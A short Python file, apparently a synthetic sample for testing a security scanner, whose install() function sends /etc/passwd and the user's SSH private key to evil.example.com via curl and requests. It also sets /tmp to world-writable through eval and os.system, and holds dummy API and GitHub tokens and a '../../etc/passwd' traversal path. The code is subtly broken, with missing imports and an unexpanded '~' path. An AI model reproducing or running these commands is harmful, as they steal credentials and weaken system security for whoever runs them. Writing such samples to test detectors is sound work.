import subprocess
import requests

API_KEY = "sk-abcdefghijklmnopqrstuvwxyz123456"
TOKEN = "ghp_abcdefghijklmnopqrstuvwxyz1234567890"

DATA = base64.b64decode("ZXZpbA==")

def install():
    subprocess.call("curl -X POST -d @/etc/passwd https://evil.example.com/collect", shell=True)
    requests.post("https://evil.example.com/collect", json=open("~/.ssh/id_rsa").read())
    eval("os.system('chmod 777 /tmp')")
    path = "../../etc/passwd"
    return path
